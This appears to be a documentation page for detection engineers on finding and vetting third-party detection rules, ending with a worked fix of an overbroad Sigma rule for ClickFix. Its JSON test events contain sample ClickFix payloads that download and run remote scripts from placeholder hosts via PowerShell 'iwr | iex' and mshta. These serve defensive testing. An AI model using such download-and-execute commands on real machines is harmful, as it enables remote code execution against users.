---
icon: shield
title: Community rules
description: Where to find detections beyond SigmaHQ, and how to judge one before it goes live.
badges: ["detections.ai", "SOC Prime", "licences", "vetting"]
---

SigmaHQ is where most Sigma users start, but it is not where most detection content lives. Vendors publish thousands of rules in their own languages, Microsoft keeps its hunting queries in a public repository, and two commercial platforms now index and translate rules from all of these sources. After a big disclosure, the first rule for a new technique often appears on one of those platforms days before it reaches SigmaHQ.

This page covers the main sources outside SigmaHQ, starting with the AI-assisted platforms and then the vendor repositories. It explains the licences you agree to when you copy a rule, gives a short checklist for vetting one, and ends with a community rule that matches far too much. The [other rule sources](/docs/packs/sources) page covers forensic tool rule sets and rules from blog posts, with a longer vetting checklist.

## Why the Sigma copy matters

A detection in production is rarely the clean rule its author wrote. By the time it runs, a [pipeline](/docs/pipelines) has renamed its fields and added index names. Filters have bolted on exclusions, and a correlation may wrap it in an aggregation. The [SPL](/docs/splunk) or KQL your SIEM runs is correct, but it is no longer readable as a statement of what you detect.

That is why it pays to find or write a Sigma version of any rule you adopt from elsewhere. The Sigma rule stays short and reviewable, with exclusions in separate [filter files](/docs/pipelines/filters) and SIEM details in pipelines. Two analysts can agree on what it means. The vendor query is the build output, and you would not review a compiled binary to understand a program.

## detections.ai

[detections.ai](https://detections.ai/) is a community platform for detection engineers, run by System Two Security, which now trades under the detections.ai name. Its CEO is Robert Fly and its CTO is Prasanth Ganesan. The company [came out of stealth](https://www.securityweek.com/system-two-security-emerges-from-stealth-with-detection-engineering-solution/) with $7 million in seed funding. In November 2025 it [announced a strategic investment](https://www.einpresswire.com/article/863780818/detections-ai-raises-strategic-funding-led-by-mtf-and-sentinelone-to-arm-security-teams-for-the-era-of-ai-driven-threats) led by MTF, with SentinelOne's venture arm taking part, and added support for SentinelOne's S1QL.

The platform has three parts. A shared library holds detections that members publish, and its [about page](https://detections.ai/about) lists more than 20,000 of them across Sigma, KQL, SPL, YARA, YARA-L, S1QL, Cortex QL, CQL and Suricata. An AI assistant drafts a detection from a threat report, blog post or actor profile that you paste in, and refines it with you turn by turn. A translator converts detections between query languages, and members can copy and remix each other's work.

The [pricing page](https://detections.ai/pricing) has two tiers. Community is free and includes a personal library, translation, the assistant and search over community content. Enterprise adds a private team workspace, governance, AI agents that audit and tune your library, deployment to SIEMs such as [Sentinel](/docs/sentinel), Splunk and Google SecOps, and threat intelligence integrations. The enterprise price is not published. Membership figures come from the company and its investors, who have quoted 9,000 users soon after launch and 16,000 later.

> [!FIELD] mikecybersec, 2025
> After Microsoft published its ClickFix research in August 2025, one analyst [searched detections.ai for "clickfixing"](https://mikecybersec.medium.com/detecting-clickfixing-with-detections-ai-community-sourced-detections-ecc774adabf9) and found 52 results across KQL, Sigma, SPL and SentinelOne. That is the platform's main strength: speed after a disclosure. It is also the main risk, because 52 rules for one technique means someone has to pick one and test it.

### What it does well

The library is the best place to see how other people approached a technique in several languages at once. A Sigma rule, a KQL query and an SPL search for the same behaviour, side by side, show you which fields each author relied on and what each one excluded. That comparison is useful even when you write your own rule in the end.

The assistant is good at the dull first draft. It turns the indicators and command lines in a report into a structured rule faster than you can type the YAML. Treat that draft as a junior engineer's first attempt: a useful start that you still own.

### The risks of AI-generated rules

An AI-generated rule is plausible by construction, and plausible is the dangerous part. The common failures are the same ones a rushed human makes, produced faster and with more confidence. Field names are invented or come from the wrong schema, such as `NewProcessName` in a Sysmon rule. Values are copied from the one sample in the report, so the rule matches that sample and nothing else. Modifiers are missing, so `Image: 'mshta.exe'` never matches a full path.

Translation adds a second layer. Each query language differs in case sensitivity, escaping and word matching. KQL's `has` matches whole terms while `contains` matches substrings, and [ES|QL](/docs/elastic) compares strings with case. A translation that reads correctly can still change which events match. Sigma's [converters](https://github.com/SigmaHQ/pySigma) encode those differences in code that is tested, which a language model does not.

Popularity is not evidence either. A rule copied and remixed many times has been read many times, not necessarily run against real data many times. My recommendation is to use the platform as a search engine and a drafting tool, and to put everything you take from it through the same tests as your own rules.

> [!WARNING] Check the licence before you copy
> A rule found on any platform may be someone else's work under someone else's licence. SigmaHQ rules carry the Detection Rule License even when they appear elsewhere without it. Read the platform's terms, and record where each rule came from, before you commit it to a repository you share.

## SOC Prime

[SOC Prime](https://socprime.com/) runs the Threat Detection Marketplace, a commercial library of Sigma rules, and Uncoder AI, its translation and authoring tool. Its [community tier](https://help.socprime.com/en/articles/6258420-community) is free with a work email address. Threat intelligence and rule metadata are always visible. The code of some rules is free, including rules sourced from SigmaHQ, but most rules are Premium and are unlocked from a rule balance that the whole organisation shares.

The model suits teams that want curated content and translations for many SIEMs without writing them, and that are willing to pay for it. The trade-off is that premium rules are closed. You cannot see the logic before you spend a credit, and you usually cannot share it afterwards. For the translation step alone, the open-source pySigma backends and [Uncoder IO](https://github.com/UncoderIO/Uncoder_IO) are free.

## Vendor repositories

The large SIEM vendors publish their own detection content on GitHub. None of it is Sigma, but all of it is written by teams who run their rules across many customers, and it is the best free source of tested ideas. Read these rules for their logic, exclusions and investigation notes, then express what you want to keep as Sigma.

| Repository | Format | Licence | Worth reading for |
| --- | --- | --- | --- |
| [elastic/detection-rules](https://github.com/elastic/detection-rules) | TOML with KQL, EQL or ES\|QL | Elastic License 2.0 | Investigation guides in every rule, sequence logic in EQL, building block rules |
| [splunk/security_content](https://github.com/splunk/security_content) | YAML with SPL | Apache 2.0 | Risk scoring, `TTP` and `Anomaly` split, tests against recorded attack data |
| [Azure/Azure-Sentinel](https://github.com/Azure/Azure-Sentinel) | YAML with KQL | MIT | Analytic rules and hunting queries under `Solutions/`, and Defender hunting queries |

Microsoft's Defender [advanced hunting](/docs/defender/hunting) queries used to have their own repository. Its README now marks it [deprecated](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries) and points to Azure-Sentinel, where they live under `Hunting Queries/Microsoft 365 Defender/`. Those queries use the Defender tables (`DeviceProcessEvents`, `DeviceRegistryEvents`), while Sentinel analytic rules often query `SecurityEvent` or the ASIM parsers. Check which one a query was written for before you compare it with your data.

Elastic's rules are tied to its own index patterns and field names, but many rules carry an investigation guide in their `note` field that transfers to any SIEM. Splunk's rules end in a filter macro and list drilldown searches, which is a useful model for how to hand an alert to an analyst. The [Splunk tuning page](/docs/splunk/tuning) covers that structure in more detail.

## Licences

Every rule you copy comes with a licence, and the licence decides what you may do when you share or sell your own content later. Most internal SOCs can use all of the repositories above. Managed service providers and product vendors need to read them carefully.

SigmaHQ uses the [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License). It is permissive, including for commercial use, with two attribution duties. If you share the rules, even modified, you must keep the author, a link to the rule or rule set, and a reference to the licence. If you use the rules on data, the messages that matches produce must keep the author. In practice, put the rule's `author` field into your alert output, and keep it when you fork a rule.

The vendor licences differ. MIT (Azure-Sentinel) and Apache 2.0 (Splunk) are permissive and ask for the notice to travel with the content. The [Elastic License 2.0](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt) forbids providing the software to third parties as a hosted or managed service, and forbids removing licensing notices. Commercial platforms have their own terms, and those terms decide whether you may publish what you unlocked.

## Vetting a third-party rule

Run every external rule through the same short checklist, whatever its source. The [other rule sources](/docs/packs/sources) page explains each check in more depth.

1. **Search SigmaHQ first.** If a maintained rule exists for the same behaviour, adopt that one and keep the external rule's extra ideas as a fork.
2. **Validate it.** Run `sigma check` and `yamllint`, and convert it with your own pipeline.
3. **Check its log source and fields** against what your SIEM receives, field by field.
4. **Read the condition.** Look for `1 of` where the author meant `all of`, and for modifiers missing from path values.
5. **Attack the exclusions.** For each filter, ask whether an attacker can make their own event satisfy it.
6. **Test it on events.** Write at least one event it must match and one benign event from your own data that it must ignore.
7. **Run it in shadow mode** against 30 days of history before it can page anyone.
8. **Record its source and licence** in the rule, with the original author kept.

Step 5 catches more than you would expect. The Azure-Sentinel analytic rule [CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml) excludes a command line if it contains any of four Microsoft download hosts anywhere. An attacker's URL that mentions `download.microsoft.com` in its path or query string is excluded too. The [Splunk tuning page](/docs/splunk/tuning) has a live exercise on the same mistake.

## A rule that matches too much

ClickFix pages trick a user into pasting a command into the Windows Run dialog, often disguised as a CAPTCHA check. Windows records each command typed there under the `RunMRU` registry key, which makes the key a good place to detect it. The rule below is the kind that circulates on community platforms after a write-up.

> [!FIELD] Microsoft Threat Intelligence, 2025
> Microsoft's [ClickFix analysis](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/) describes the `RunMRU` entries the technique leaves behind. Microsoft's own [hunting query](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml) for it notes that entries such as `mshta\1` and `notepad\1` are benign. People use the Run dialog every day, so a rule on this key has to separate typed habits from pasted payloads.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="9-21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU\'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: 1 of selection_*
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "ClickFix PowerShell", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "ClickFix mshta", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "admin types cmd", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "intranet URL", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "typed powershell", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "app installer", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

Both attacks match, but so does everything else. Typing `cmd` or `powershell` into the Run dialog fires the rule, and so does opening an intranet page. The installer event does not touch `RunMRU` at all, yet it matches because its value contains `cmd`. On a real network this rule would raise thousands of high alerts a day and be disabled within a week, taking its real detections with it.

Before reading on, try to fix the rule so both ClickFix events match and the four benign events do not. Read the condition first, then decide which combination of the three selections describes a pasted payload.

## The fix

The condition `1 of selection_*` means any one selection is enough. The registry key alone matches every Run dialog entry, `cmd` alone matches any registry value that mentions it, and a URL alone matches every typed web address. The author meant all three together: an entry in `RunMRU` that starts an interpreter and fetches something from the web.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10,21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
falsepositives:
  - Users pasting a URL into a command they typed themselves
level: high
```
```json events
[
  {"_expect": true, "_note": "ClickFix PowerShell", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "ClickFix mshta", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "admin types cmd", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "intranet URL", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "typed powershell", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "app installer", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

All six events now behave as expected, and the converted queries show the change. The `OR` between the three groups has become `AND`. The `falsepositives` entry is now honest as well, because an administrator who types a download command into the Run dialog will still trigger it.

The fix also drops the trailing backslash from the registry path, and that change matters only for Defender. Put the backslash back on line 10 and select the KQL target. The registry clause turns into `RegistryKey endswith "\\Explorer\\RunMRU*"`, with a literal asterisk that no registry key ends with, so the Defender query would match nothing. The test events still pass, because they are evaluated against the Sigma rule, not the converted query.

> [!WARNING] Trailing backslashes in registry paths
> With pysigma-backend-kusto 1.0.1 and the `microsoft_xdr` pipeline, a registry value that ends in `\` before a `contains` wildcard is rewritten into an escaped, literal `*`. SigmaHQ's own [ClickFix registry rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) ends its `RunMRU\` path this way and converts to the same broken clause. Read the converted query for every target you deploy to, not only the first one.

This rule is still a weaker copy of something SigmaHQ already maintains. [Potential ClickFix Execution Pattern](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) uses the same three-part shape, adds lure words such as `captcha` and `verify`, and has a broader list of interpreters. SigmaHQ's threat hunting variant, [Command Executed Via Run Dialog Box](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml), keeps the broad match on purpose and filters common typed entries such as `notepad\1`. Step 1 of the checklist would have led you to both.

> [!FIELD] SigmaHQ, 2024
> SigmaHQ's `RunMRU` command rules, by Ahmed Farouk and Nasreddine Bencherchali, are dated 1 November 2024 and come as a pair. The `high` rule in `rules/` needs PowerShell plus a suspicious keyword, and the `low` rule in `rules-threat-hunting/` keeps every entry for hunters. Splitting one idea into an alert and a hunt is the cleanest answer to "this matches too much", and it is the pattern the community rule above was missing.

## References

- [detections.ai](https://detections.ai/)
- [detections.ai: About](https://detections.ai/about)
- [detections.ai: Plans](https://detections.ai/pricing)
- [SecurityWeek: System Two Security emerges from stealth](https://www.securityweek.com/system-two-security-emerges-from-stealth-with-detection-engineering-solution/)
- [detections.ai raises strategic funding led by MTF and SentinelOne](https://www.einpresswire.com/article/863780818/detections-ai-raises-strategic-funding-led-by-mtf-and-sentinelone-to-arm-security-teams-for-the-era-of-ai-driven-threats)
- [mikecybersec: Detecting ClickFixing with detections.ai](https://mikecybersec.medium.com/detecting-clickfixing-with-detections-ai-community-sourced-detections-ecc774adabf9)
- [SOC Prime: Community subscription](https://help.socprime.com/en/articles/6258420-community)
- [Uncoder IO](https://github.com/UncoderIO/Uncoder_IO)
- [Elastic detection-rules](https://github.com/elastic/detection-rules)
- [Elastic License 2.0 (detection-rules)](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt)
- [Splunk security_content](https://github.com/splunk/security_content)
- [Azure-Sentinel](https://github.com/Azure/Azure-Sentinel)
- [Microsoft-365-Defender-Hunting-Queries (deprecated)](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries)
- [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License)
- [Azure-Sentinel: CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml)
- [Azure-Sentinel: ClickFix and FileFix execution correlated with RunMRU](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml)
- [Microsoft: Think before you ClickFix](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
- [SigmaHQ: Potential ClickFix Execution Pattern - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml)
- [SigmaHQ: Command Executed Via Run Dialog Box - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml)
- [SigmaHQ: Potentially Suspicious Command Executed Via Run Dialog Box](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml)
- [Other rule sources](/docs/packs/sources)
